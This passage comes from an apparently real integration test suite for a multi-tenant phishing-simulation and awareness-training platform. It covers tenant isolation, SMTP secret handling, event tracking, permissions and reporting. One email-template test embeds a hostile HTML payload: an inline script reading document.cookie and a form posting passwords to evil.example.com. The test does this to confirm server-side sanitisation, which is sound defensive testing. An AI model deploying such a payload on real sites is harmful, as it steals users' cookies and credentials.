    { method: 'POST', body: JSON.stringify({ name: `No content ${stamp}`, objective: 'REDUCE_CLICKS', employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  assert(noContentStatus === 400, 'a campaign with neither a scenario nor an email template is rejected');

  const { status: customCampaignStatus, body: customCampaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Option A ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: created.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  assert(customCampaignStatus === 201 || customCampaignStatus === 200, `a fully custom ("Option A") campaign with only an email template (no scenario) can be created (${JSON.stringify(customCampaign)})`);
  assert(!customCampaign.scenarioId, 'the Option A campaign has no scenarioId');

  const { status: launchStatus } = await api(`/campaigns/${customCampaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  assert(launchStatus === 201 || launchStatus === 200, 'the Option A campaign launches successfully using only its email template');

  // --- delete ---
  const { status: deleteStatus } = await api(`/email-templates/${duplicate.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert(deleteStatus === 200 || deleteStatus === 204, 'template deletion succeeds');
  const { status: getAfterDeleteStatus } = await api(`/email-templates/${duplicate.id}`, {}, orgA.accessToken);
  assert(getAfterDeleteStatus === 404, 'deleted template is genuinely gone (404 on refetch, not just hidden client-side)');
}

async function testSmtpConfigIsolation(orgA, orgB) {
  console.log('\nSMTP config isolation and secret handling');

  const { status: upsertStatus, body: config } = await api(
    '/settings/smtp',
    { method: 'PUT', body: JSON.stringify({ host: 'smtp.example.com', port: 587, encryption: 'STARTTLS', username: 'user', password: 'super-secret', fromEmail: 'send@example.com', fromName: 'Org A' }) },
    orgA.accessToken,
  );
  assert(upsertStatus === 200 || upsertStatus === 201, 'org A can configure its own SMTP settings');
  assert(!('password' in config) && !('passwordEncrypted' in config), 'the SMTP password is never returned by the API, not even encrypted');
  assert(config.hasPassword === true, 'the API exposes only a boolean flag for password presence');

  const { status: orgBReadStatus, body: orgBConfig } = await api('/settings/smtp', {}, orgB.accessToken);
  assert(orgBReadStatus === 200 && orgBConfig === null, "org B has no visibility into org A's SMTP configuration");

  const analyst = await login('analyst@humely.io', 'password');
  const { status: analystSmtpStatus } = await api('/settings/smtp', {}, analyst.accessToken);
  assert(analystSmtpStatus === 403, 'ANALYST cannot access SMTP settings at all');

  // reload after save to prove the config was truly written to the DB, not just echoed back
  const { status: reloadStatus, body: reloaded } = await api('/settings/smtp', {}, orgA.accessToken);
  assert(reloadStatus === 200 && reloaded.host === 'smtp.example.com' && reloaded.hasPassword === true, 'reloading the SMTP config from a fresh GET confirms real persistence, including the password flag');
}

async function testSmtpConnectionAndTestEmailErrors(orgA) {
  console.log('\nSMTP connection test / send-test-email friendly error handling');

  // point at a host that cannot possibly answer, to force a connection failure
  await api(
    '/settings/smtp',
    { method: 'PUT', body: JSON.stringify({ host: 'smtp.invalid.nonexistent.example', port: 587, encryption: 'STARTTLS', username: 'user', password: 'super-secret', fromEmail: 'send@example.com', fromName: 'Org A' }) },
    orgA.accessToken,
  );

  const { status: testConnStatus, body: testConnBody } = await api('/settings/smtp/test-connection', { method: 'POST' }, orgA.accessToken);
  assert(testConnStatus === 200 || testConnStatus === 201, 'test-connection endpoint responds even on failure (does not 500)');
  assert(testConnBody.success === false, 'test-connection reports failure for an unreachable host');
  const connMessage = String(testConnBody.error ?? '');
  assert(connMessage.length > 0, 'test-connection returns a human-readable message');
  assert(!/ENOTFOUND|ECONNREFUSED|ETIMEDOUT|errno|Error:/.test(connMessage), `test-connection error message stays user-friendly and hides raw SMTP/network internals (got: ${connMessage})`);

  const { status: testEmailStatus, body: testEmailBody } = await api(
    '/settings/smtp/test-email',
    { method: 'POST', body: JSON.stringify({ to: 'destination@example.com' }) },
    orgA.accessToken,
  );
  assert(testEmailStatus === 200 || testEmailStatus === 201, 'send-test-email endpoint responds even on failure (does not 500)');
  assert(testEmailBody.success === false, 'send-test-email reports failure for an unreachable host');
  const emailMessage = String(testEmailBody.error ?? '');
  assert(!emailMessage.includes('super-secret'), 'the SMTP password never leaks into the test-email error message');
  assert(!/ENOTFOUND|ECONNREFUSED|ETIMEDOUT|errno|Error:/.test(emailMessage), `send-test-email error message stays user-friendly and hides raw SMTP/network internals (got: ${emailMessage})`);
}

async function testEmailTemplateIsolationSymmetry(orgA, orgB) {
  console.log('\nEmail template isolation symmetry (mirrors page-template checks)');
  const stamp = Date.now();
  const maliciousBody = '<div onclick="alert(1)">Hi</div><script>alert(document.cookie)</script><form action="https://evil.example.com/collect" method="post"><input name="password" type="password" /></form>';

  const { status: createStatus, body: template } = await api(
    '/email-templates',
    { method: 'POST', body: JSON.stringify({ name: `Email tpl ${stamp}`, subject: 'Sujet', category: 'Général', contentType: 'HTML', body: maliciousBody }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create a custom email template');
  assert(!template.body.includes('<script') && !template.body.includes('onclick'), 'email template body is sanitized server-side just like page templates');

  const { status: crossReadStatus } = await api(`/email-templates/${template.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's private email template");

  const { status: crossUpdateStatus } = await api(
    `/email-templates/${template.id}`,
    { method: 'PATCH', body: JSON.stringify({ name: 'Hijacked', subject: 'x', category: 'Général', contentType: 'HTML', body: '<p>hijacked</p>' }) },
    orgB.accessToken,
  );
  assert(crossUpdateStatus === 404, "org B cannot modify org A's private email template");

  const { status: crossDuplicateStatus } = await api(`/email-templates/${template.id}/duplicate`, { method: 'POST' }, orgB.accessToken);
  assert(crossDuplicateStatus === 404, "org B cannot duplicate org A's private email template");

  const { status: crossDeleteStatus } = await api(`/email-templates/${template.id}`, { method: 'DELETE' }, orgB.accessToken);
  assert(crossDeleteStatus === 404, "org B cannot delete org A's private email template");

  const { body: orgBLibrary } = await api('/email-templates', {}, orgB.accessToken);
  assert(!orgBLibrary.some((t) => t.id === template.id), "org A's private email template never appears in org B's library listing");

  const { status: adminAsTenantStatus } = await api('/admin/email-templates', {}, orgA.accessToken);
  assert(adminAsTenantStatus === 403, 'a regular tenant OWNER cannot access the platform-admin email-template endpoints');
}

async function testTrackingFunnelAndAnalytics(orgA, orgB) {
  console.log('\nTracking funnel, deduplication, awareness score and analytics endpoints');
  const stamp = Date.now();

  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `funnel-${stamp}@example.com`, firstName: 'Funnel', lastName: 'Test' }) }, orgA.accessToken);
  const { body: pageTemplate } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Funnel landing ${stamp}`, category: 'Général', contentType: 'HTML', body: '<h1>Connexion</h1><form><input name="password" type="password"/><button>Go</button></form>' }) },
    orgA.accessToken,
  );
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const scenarioId = scenarios[0]?.id;

  const { body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Funnel ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, landingPageTemplateId: pageTemplate.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  const { status: launchStatus, body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  assert(launchStatus === 201 || launchStatus === 200, 'funnel test campaign launches');
  assert(Array.isArray(launch._devTrackingUrls) && launch._devTrackingUrls.length === 1, 'non-production launch response exposes a dev-only tracking URL used to drive this very test (never present when NODE_ENV=production)');
  const trackingUrl = launch._devTrackingUrls[0].trackingUrl;
  const recipientId = launch._devTrackingUrls[0].recipientId;
  const token = trackingUrl.split('/t/')[1];

  // Delivery may run through the BullMQ worker asynchronously; poll briefly for the SENT event.
  let sentRecorded = false;
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body: pending } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
    if (pending.kpis.sent >= 1) { sentRecorded = true; break; }
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(sentRecorded, 'the SENT event lands before we start firing tracking events (delivery completed)');

  // Fire every event, several duplicated, to exercise deduplication (unique vs total).
  await fetch(`${trackingUrl}/pixel`);
  await fetch(`${trackingUrl}/pixel`);
  const clickRes = await fetch(trackingUrl, { redirect: 'manual' });
  assert(clickRes.status === 302, 'clicking the simulation link redirects');
  const landingUrl = `${PUBLIC_URL}/p/${token}`;
  await fetch(landingUrl);
  await fetch(landingUrl);
  await fetch(`${landingUrl}/submit`, { method: 'POST' });
  const { body: reportResult } = await api(`/public/simulation/${token}/report`, { method: 'POST' });
  assert(reportResult.reported === true, 'reporting the simulation succeeds');

  const { body: report } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
  const byKey = Object.fromEntries(report.funnel.map((s) => [s.key, s]));
  assert(byKey.opened.unique === 1 && byKey.opened.total === 2, `unique opens dedup correctly while total counts every open (got unique=${byKey.opened.unique}, total=${byKey.opened.total})`);
  assert(byKey.clicked.unique === 1 && byKey.clicked.total === 1, 'unique/total clicks match a single click');
  assert(byKey.visited.unique === 1 && byKey.visited.total === 2, 'landing page visit is deduplicated to 1 unique visitor with 2 total visits');
  assert(byKey.submitted.unique === 1 && byKey.reported.unique === 1, 'submission and report are each recorded once');
  assert(report.kpis.openRate === 1 && report.kpis.clickRate === 1 && report.kpis.submissionRate === 1 && report.kpis.reportRate === 1, 'all rates read 100% for a single fully-engaged recipient');
  assert(report.kpis.openDetectedUnique === 1 && report.kpis.openInferredUnique === 0, 'the open was detected via the pixel, not merely inferred from the click');
  assert(report.kpis.awarenessScore === 20 && report.kpis.reportedAfterFailureUnique === 1, `reporting after submitting is not a detection: the mistake counts (0), plus 20 for the reflex (got ${report.kpis.awarenessScore})`);
  assert(report.narrative.length === 3 && report.narrative.every((line) => typeof line === 'string' && line.length > 0), 'the report includes dynamically generated narrative sentences');
  assert(report.insights.length === 0, 'a 100% click rate on ONE recipient is not turned into a point of attention (sample under 10 sends: no finding is drawn from it)');

  const { body: recipients } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgA.accessToken);
  const row = recipients.items.find((r) => r.recipientId === recipientId);
  assert(row?.badge === 'AT_RISK' && row?.reported === true && row?.reportedAfterFailure === true, 'a recipient who submitted, then reported, stays AT_RISK and the late report is shown as such');
  assert(row.opened && row.clicked && row.visited && row.submitted && row.reported, 'the recipient row exposes every behavior flag used to build the badge');

  const { body: timeline } = await api(`/campaigns/${campaign.id}/report/recipients/${recipientId}/timeline`, {}, orgA.accessToken);
  const types = timeline.map((e) => e.eventType);
  assert(types[0] === 'QUEUED' && types.includes('SENT') && types.includes('REPORTED'), 'the individual timeline is chronological and covers the full journey');
  assert(types.filter((t) => t === 'OPENED').length === 2, 'the timeline preserves every individual event, including repeats, for full auditability');
  assert(!JSON.stringify(timeline).toLowerCase().includes('password'), 'the timeline never contains any value submitted through the simulated form');

  const csvResponse = await fetch(`${API_URL}/campaigns/${campaign.id}/report/export.csv`, { headers: { Authorization: `Bearer ${orgA.accessToken}` } });
  const csvText = await csvResponse.text();
  assert(csvResponse.status === 200 && csvText.includes('Funnel') && csvText.includes('AT_RISK'), 'the CSV export contains the recipient row with its computed badge');

  // Cross-org isolation on every new analytics surface.
  assert((await api(`/campaigns/${campaign.id}/report`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's campaign report");
  assert((await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's recipient list");
  assert((await api(`/campaigns/${campaign.id}/report/recipients/${recipientId}/timeline`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's recipient timeline");
  const forgedCompare = await api(`/campaigns/compare?ids=${campaign.id}`, {}, orgB.accessToken);
  assert(forgedCompare.status === 200 && Array.isArray(forgedCompare.body) && forgedCompare.body.length === 0, "org B forging org A's campaign ID into the comparison endpoint gets an empty result, not org A's data");

  const { body: dashboard } = await api('/dashboard?period=30d', {}, orgA.accessToken);
  assert(dashboard.kpis.awarenessScore.value >= 0, 'the dashboard exposes an org-wide awareness score built from the same scoring logic');
}

async function testUserManagementAndPermissions(orgA, orgB) {
  console.log('\nGranular permissions: creation, custom grants/revokes, immediate enforcement, isolation');
  const stamp = Date.now();

  // --- create a user with a role-exceeding custom grant ---
  const { status: createStatus, body: analystPlus } = await createMember({ firstName: 'Ana', lastName: 'Lyst', email: `analyst-plus-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionGrants: ['templates.create', 'templates.edit_own'] }, orgA.accessToken);
  assert(createStatus === 201 || createStatus === 200, `OWNER can create a user with a role + custom grant (${JSON.stringify(analystPlus)})`);
  assert(analystPlus.rolePermissions.includes('campaigns.view') && !analystPlus.rolePermissions.includes('templates.create'), 'role permissions reflect the ANALYST defaults alone');
  assert(analystPlus.effectivePermissions.includes('templates.create') && analystPlus.effectivePermissions.includes('campaigns.view'), 'effective permissions merge role defaults with the custom grant');

  const analystPlusSession = await login(`analyst-plus-${stamp}@example.com`, 'Password123!');
  assert((await api('/campaigns', {}, analystPlusSession.accessToken)).status === 200, 'the custom user retains the ANALYST role default (campaigns.view)');
  const { status: grantedCreateStatus } = await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Own tpl ${stamp}`, category: 'Général', contentType: 'HTML', body: '<p>x</p>' }) }, analystPlusSession.accessToken);
  assert(grantedCreateStatus === 201 || grantedCreateStatus === 200, 'the granted templates.create permission actually unlocks the endpoint, beyond what ANALYST alone allows');
  assert((await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: 'nope', objective: 'REDUCE_CLICKS' }) }, analystPlusSession.accessToken)).status === 403, 'permissions never granted (campaigns.create) still deny access');

  // --- deny (revoke) wins over a role default, and takes effect on the very next request with the SAME token ---
  const { status: revokeStatus, body: revoked } = await api(`/users/${analystPlus.id}`, { method: 'PATCH', body: JSON.stringify({ permissionRevokes: ['campaigns.view'] }) }, orgA.accessToken);
  assert(revokeStatus === 200, 'OWNER can revoke a role-default permission from a user');
  assert(!revoked.effectivePermissions.includes('campaigns.view'), 'the revoked permission is absent from the freshly computed effective set');
  const revokedCallStatus = (await api('/campaigns', {}, analystPlusSession.accessToken)).status;
  assert(revokedCallStatus === 403, `the SAME still-valid JWT is denied immediately after the revoke — no re-login needed (got ${revokedCallStatus})`);

  // --- role elevation requires administration.roles.manage; ADMIN lacks it by default ---
  const { body: plainAdmin } = await createMember({ firstName: 'Ad', lastName: 'Min', email: `admin-${stamp}@example.com`, password: 'Password123!', role: 'ADMIN' }, orgA.accessToken);
  const adminSession = await login(`admin-${stamp}@example.com`, 'Password123!');
  const { status: adminPromoteStatus } = await createMember({ firstName: 'X', lastName: 'Y', email: `should-fail-${stamp}@example.com`, password: 'Password123!', role: 'OWNER' }, adminSession.accessToken);
  assert(adminPromoteStatus === 403, 'an ADMIN cannot create an OWNER — administration.roles.manage is not an ADMIN default');
  const { status: ownerPromoteStatus } = await createMember({ firstName: 'X', lastName: 'Y', email: `should-work-${stamp}@example.com`, password: 'Password123!', role: 'ADMIN' }, orgA.accessToken);
  assert(ownerPromoteStatus === 201 || ownerPromoteStatus === 200, 'an OWNER (holding administration.roles.manage) can create an ADMIN');

  // --- editing permissions requires administration.permissions.manage; ADMIN lacks it by default ---
  const { status: adminEditPermsStatus } = await api(`/users/${plainAdmin.id}`, { method: 'PATCH', body: JSON.stringify({ permissionGrants: ['smtp.edit'] }) }, adminSession.accessToken);
  assert(adminEditPermsStatus === 403, 'an ADMIN cannot grant custom permissions to anyone — administration.permissions.manage is not an ADMIN default');

  // --- self-protection ---
  const { status: selfRoleStatus } = await api('/users/' + orgA.user.id, { method: 'PATCH', body: JSON.stringify({ role: 'ANALYST' }) }, orgA.accessToken);
  assert(selfRoleStatus === 403, 'a user cannot change their own role via this endpoint');
  assert((await api('/users/' + orgA.user.id, { method: 'PATCH', body: JSON.stringify({ isActive: false }) }, orgA.accessToken)).status === 400, 'the old global "isActive" switch is no longer accepted at all');
  const { status: selfDeleteStatus } = await api('/users/' + orgA.user.id, { method: 'DELETE' }, orgA.accessToken);
  assert(selfDeleteStatus === 403, 'a user cannot remove themselves from the organization');

  // --- removing a member (from THIS organization only) ends their access ---
  const { status: deactivateStatus } = await api(`/users/${plainAdmin.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert(deactivateStatus === 200 || deactivateStatus === 204, 'OWNER can remove another member from the organization');
  const { status: loginAfterDeactivateStatus } = await api('/auth/login', { method: 'POST', body: JSON.stringify({ email: `admin-${stamp}@example.com`, password: 'Password123!' }) });
  assert(loginAfterDeactivateStatus === 401, 'a removed member with no other organization can no longer sign in');

  // --- templates.edit_own vs templates.edit_org ---
  const { body: ownerTemplate } = await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Owner tpl ${stamp}`, category: 'Général', contentType: 'HTML', body: '<p>owner</p>' }) }, orgA.accessToken);
  const { status: editOwnOnOthersStatus } = await api(`/page-templates/${ownerTemplate.id}`, { method: 'PATCH', body: JSON.stringify({ name: 'hijack attempt', category: 'Général', contentType: 'HTML', body: '<p>x</p>' }) }, analystPlusSession.accessToken);
  assert(editOwnOnOthersStatus === 403, "templates.edit_own does not let a user edit someone else's template");

  const { body: editOrgUser } = await createMember({ firstName: 'Ed', lastName: 'Itor', email: `editor-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionGrants: ['templates.edit_org'] }, orgA.accessToken);
  const editorSession = await login(`editor-${stamp}@example.com`, 'Password123!');
  const { status: editOrgStatus } = await api(`/page-templates/${ownerTemplate.id}`, { method: 'PATCH', body: JSON.stringify({ name: 'edited by org-editor', category: 'Général', contentType: 'HTML', body: '<p>x</p>' }) }, editorSession.accessToken);
  assert(editOrgStatus === 200, "templates.edit_org lets a user edit any of the organization's templates, without templates.edit_own");
  void editOrgUser;

  // --- cross-org isolation on the users endpoint itself ---
  assert((await api(`/users/${analystPlus.id}`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's user by ID");
  assert((await api(`/users/${analystPlus.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: 'Hijack' }) }, orgB.accessToken)).status === 404, "org B cannot modify org A's user");
  assert((await api(`/users/${analystPlus.id}`, { method: 'DELETE' }, orgB.accessToken)).status === 404, "org B cannot remove org A's member");
  const { body: orgBUsers } = await api('/users', {}, orgB.accessToken);
  assert(!orgBUsers.some((u) => u.id === analystPlus.id), "org A's users never appear in org B's user list");

  // --- unknown permission keys are rejected outright ---
  const { status: invalidKeyStatus } = await createMember({ firstName: 'Bad', lastName: 'Key', email: `badkey-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionGrants: ['not.a.real.permission'] }, orgA.accessToken);
  assert(invalidKeyStatus === 400, 'an unknown permission key in a grant is rejected with a validation error, not silently ignored or accepted');
}

async function testDashboardOrderingAndPermissionAwareDashboard(orgA) {
  console.log('\nCampaign ordering (most recent first) and permission-aware dashboard');
  const stamp = Date.now();

  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `sortcheck-${stamp}@example.com`, firstName: 'Sort', lastName: 'Check' }) }, orgA.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const scenarioId = scenarios[0]?.id;

  const { body: first } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Sort order A ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [employee.id] }) }, orgA.accessToken);
  const { body: second } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Sort order B ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [employee.id] }) }, orgA.accessToken);

  const { body: campaignList } = await api('/campaigns', {}, orgA.accessToken);
  const indexFirst = campaignList.findIndex((c) => c.id === first.id);
  const indexSecond = campaignList.findIndex((c) => c.id === second.id);
  assert(indexFirst > -1 && indexSecond > -1 && indexSecond < indexFirst, 'campaigns are ordered most-recently-created first (created_at DESC), not creation order');

  // --- permission-aware dashboard: analytics.view alone gets headline KPIs but not detailed charts ---
  const { body: basicUser } = await createMember({ firstName: 'Basic', lastName: 'View', email: `basicview-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  void basicUser;
  const basicSession = await login(`basicview-${stamp}@example.com`, 'Password123!');
  const { status: basicDashStatus, body: basicDash } = await api('/dashboard?period=30d', {}, basicSession.accessToken);
  assert(basicDashStatus === 200, 'ANALYST (analytics.view by default) can load the dashboard at all');
  assert(Array.isArray(basicDash.scoreTrend) && basicDash.scoreTrend.length === 0, 'without analytics.detailed.view, the score curve is redacted, not merely hidden client-side');
  assert(Array.isArray(basicDash.recentCampaigns) && basicDash.recentCampaigns.length === 0, 'without analytics.detailed.view, recent campaigns are redacted server-side');
  assert(basicDash.behaviorBreakdown === null, 'without analytics.detailed.view, the reaction breakdown is redacted server-side');
  // T1: only what the page shows — no send-day curve, open rate, status breakdown or duplicated training rate on each load.
  assert(!('trend' in basicDash) && !('campaignStatusBreakdown' in basicDash) && !('overview' in basicDash) && !('openRate' in basicDash.kpis) && !('trainingCompletionRate' in basicDash.kpis), `the dashboard payload carries no unused block (got keys ${Object.keys(basicDash).join(',')})`);
  // "À faire" comes counted with the dashboard, per reader: an ANALYST sees campaign facts (campaigns.view) and the real-report
  // queue (reports.view) — both default ANALYST permissions.
  assert(basicDash.attention?.campaigns && typeof basicDash.attention.campaigns.drafts === 'number' && basicDash.attention.realReportsToQualify && typeof basicDash.attention.realReportsToQualify.count === 'number', `"À faire" facts come with the dashboard (got ${JSON.stringify(basicDash.attention)})`);
  assert(typeof basicDash.kpis.awarenessScore.value === 'number', 'the headline KPI numbers are still present for a basic analytics.view-only user');
  // U1: the page must say these blocks are withheld, not show "no campaign" next to a score — the API says which.
  assert(basicDash.access?.detailed === false, `the redacted payload says the details were withheld (got ${JSON.stringify(basicDash.access)})`);

  // --- a user with no analytics.view at all is denied outright ---
  const { body: noAnalyticsUser } = await createMember({ firstName: 'No', lastName: 'Analytics', email: `noanalytics-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: ['analytics.view'] }, orgA.accessToken);
  void noAnalyticsUser;
  const noAnalyticsSession = await login(`noanalytics-${stamp}@example.com`, 'Password123!');
  const { status: deniedDashStatus } = await api('/dashboard?period=30d', {}, noAnalyticsSession.accessToken);
  // A member without reports.view gets no real-report queue in "À faire", without campaigns.view no campaign facts.
  await createMember({ firstName: 'No', lastName: 'Reports', email: `noreports-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: ['reports.view', 'campaigns.view'] }, orgA.accessToken);
  const noReportsSession = await login(`noreports-${stamp}@example.com`, 'Password123!');
  const { body: noReportsDash } = await api('/dashboard?period=30d', {}, noReportsSession.accessToken);
  assert(noReportsDash.attention?.realReportsToQualify === null && noReportsDash.attention?.campaigns === null, `"À faire" only carries what the reader may open (got ${JSON.stringify(noReportsDash.attention)})`);
  assert(deniedDashStatus === 403, 'a user with analytics.view explicitly revoked cannot load the dashboard endpoint at all, not even redacted');

  // --- detailed view unlocks everything ---
  const { body: detailedUser } = await createMember({ firstName: 'Detailed', lastName: 'View', email: `detailed-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionGrants: ['analytics.detailed.view'] }, orgA.accessToken);
  void detailedUser;
  const detailedSession = await login(`detailed-${stamp}@example.com`, 'Password123!');
  const { body: detailedDash } = await api('/dashboard?period=30d', {}, detailedSession.accessToken);
  assert(Array.isArray(detailedDash.recentCampaigns) && detailedDash.recentCampaigns.length > 0, 'a user granted analytics.detailed.view sees the real recent-campaigns list');
  assert(detailedDash.access?.detailed === true, 'and is told the details are complete');
}

async function testReportsOverviewAndPdfExport(orgA, orgB) {
  console.log('\nReports overview: KPIs, filters, permissions, cross-org isolation, PDF export');
  const stamp = Date.now();

  const { body: group } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Reports Group ${stamp}` }) }, orgA.accessToken);
  const { body: employee1 } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `rep1-${stamp}@example.com`, firstName: 'Rep', lastName: 'One', groupIds: [group.id] }) }, orgA.accessToken);
  const { body: employee2 } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `rep2-${stamp}@example.com`, firstName: 'Rep', lastName: 'Two', groupIds: [group.id] }) }, orgA.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const scenarioId = scenarios[0]?.id;
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Reports campaign ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [employee1.id, employee2.id] }) }, orgA.accessToken);
  await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);

  let completed = false;
  for (let attempt = 0; attempt < 20; attempt += 1) {
    const { body: state } = await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken);
    if (state?.status === 'COMPLETED') { completed = true; break; }
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(completed, 'delivery completes before we assert on the overview');

  // K1: a campaign whose last e-mail went out a moment ago has no final result — its "ignored" recipients (90 points each)
  // would lift the score. Without a filter it is named as being measured, outside every figure.
  const { status: liveStatus, body: live } = await api('/reports/overview?period=90d', {}, orgA.accessToken);
  assert(liveStatus === 200, 'reports.view can load the overview');
  const livePending = live.measurement?.pending?.find((p) => p.campaignId === campaign.id);
  assert(live.measurement?.mode === 'final' && livePending && livePending.measuredAt && new Date(livePending.measuredAt).getTime() > Date.now() + 6 * 86_400_000, `a just-completed campaign is listed as being measured, final 7 days after its last sending (got ${JSON.stringify(live.measurement)})`);
  assert(!live.campaigns.some((c) => c.campaignId === campaign.id) && !live.scoreTrend.some((p) => p.campaignId === campaign.id), 'it is in no figure, table or curve of the unfiltered overview');
  const { body: liveDashboard } = await api('/dashboard?period=30d', {}, orgA.accessToken);
  assert(liveDashboard.measurement?.pending?.some((p) => p.campaignId === campaign.id), 'the dashboard says the same: being measured, outside the score');

  // A status filter is an explicit question about those campaigns: they come as they stand.
  const { status: overviewStatus, body: overview } = await api('/reports/overview?period=90d&status=COMPLETED', {}, orgA.accessToken);
  assert(overviewStatus === 200 && overview.measurement?.mode === 'all', 'a filtered overview covers every campaign the filter keeps');
  assert(overview.hasData === true, 'the overview reports real data once a campaign has been sent');
  // T5: a fresh organisation has no previous period — no evolution is shown (null), and the report says why.
  assert(overview.comparison?.available === false && overview.comparison.reason === 'NO_PREVIOUS_DATA' && overview.kpis.clickRate.delta === null && overview.kpis.awarenessScore.delta === null, `no "+x pts" without a previous period to compare with (got ${JSON.stringify(overview.comparison)}, delta ${overview.kpis.clickRate.delta})`);
  // The rates curve is grouped by SEND day (dashboard/trend.ts): every rate is a share of that day's recipients, so it
  // stays within 0–100 %, and the curve's sends add up to the period's "sent" KPI.
  assert(overview.trend.length > 0 && overview.trend.every((t) => t.sent > 0 && [t.clickRate, t.submissionRate, t.reportRate].every((r) => r >= 0 && r <= 1)), 'each point of the rates curve is a send day with rates between 0 and 100 %');
  assert(overview.trend.reduce((sum, t) => sum + t.sent, 0) === overview.kpis.sent.value, `the curve's sends add up to the "sent" KPI (${overview.trend.reduce((sum, t) => sum + t.sent, 0)} vs ${overview.kpis.sent.value})`);
  assert(overview.kpis.campaignCount.value >= 1 && overview.kpis.participantCount.value >= 2, 'campaign and participant counts reflect what was actually created');
  // S4: one confidentiality threshold (default 5, the risk model's) — a 2-person group never shows up in the per-group table.
  assert(overview.privacy?.minGroupSize === 5 && !overview.population.some((g) => g.groupId === group.id), `a group under the confidentiality threshold is left out of the per-group table (got ${JSON.stringify(overview.privacy)})`);
  assert(Array.isArray(overview.campaigns) && overview.campaigns.some((c) => c.campaignId === campaign.id), 'the campaign comparison table includes the campaign just created');
  assert(typeof overview.scoreExplanation === 'string' && overview.scoreExplanation.length > 0, 'the score explanation is included so the PDF and the page can never disagree on its wording');

  // --- filters actually narrow the result set ---
  const { body: filteredByGroup } = await api(`/reports/overview?period=90d&status=COMPLETED&groupId=${group.id}`, {}, orgA.accessToken);
  assert(filteredByGroup.kpis.participantCount.value === 2, 'filtering by group restricts the KPI computation to that group’s recipients');
  assert(filteredByGroup.privacy?.suppressedGroup === false, 'an owner (allowed to see individual results) still sees a small group when filtering on it');
  // Every block of a group-filtered report covers the same people as its KPIs (not only the KPIs).
  const groupSent = filteredByGroup.kpis.sent.value;
  assert(Object.values(filteredByGroup.behaviorBreakdown).reduce((a, b) => a + b, 0) === groupSent, 'the behaviour donut of a group-filtered report counts that group only');
  assert(filteredByGroup.trend.reduce((sum, t) => sum + t.sent, 0) === groupSent, 'so does the rates curve');
  assert(filteredByGroup.campaigns.length > 0 && filteredByGroup.campaigns.every((c) => c.kpis.targeted <= 2), 'the campaign table shows that group’s people only, and only campaigns they received');
  assert(filteredByGroup.population.every((g) => g.sent <= groupSent), 'the per-group table is computed on those people only');
  assert(filteredByGroup.insights.every((line) => !line.includes(' global ')), 'no attention point calls a group’s rate "global"');
  const { body: filteredByStatus } = await api('/reports/overview?period=90d&status=DRAFT', {}, orgA.accessToken);
  assert(filteredByStatus.hasData === false, 'filtering by a status that matches nothing here yields an explicit empty state, not stale data');

  // --- permissions: reports.export required for the PDF, not just reports.view ---
  const { body: viewOnlyUser } = await createMember({ firstName: 'View', lastName: 'Only', email: `revieweronly-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  void viewOnlyUser;
  const viewOnlySession = await login(`revieweronly-${stamp}@example.com`, 'Password123!');
  assert((await api('/reports/overview?period=90d', {}, viewOnlySession.accessToken)).status === 200, 'ANALYST has reports.view by default');
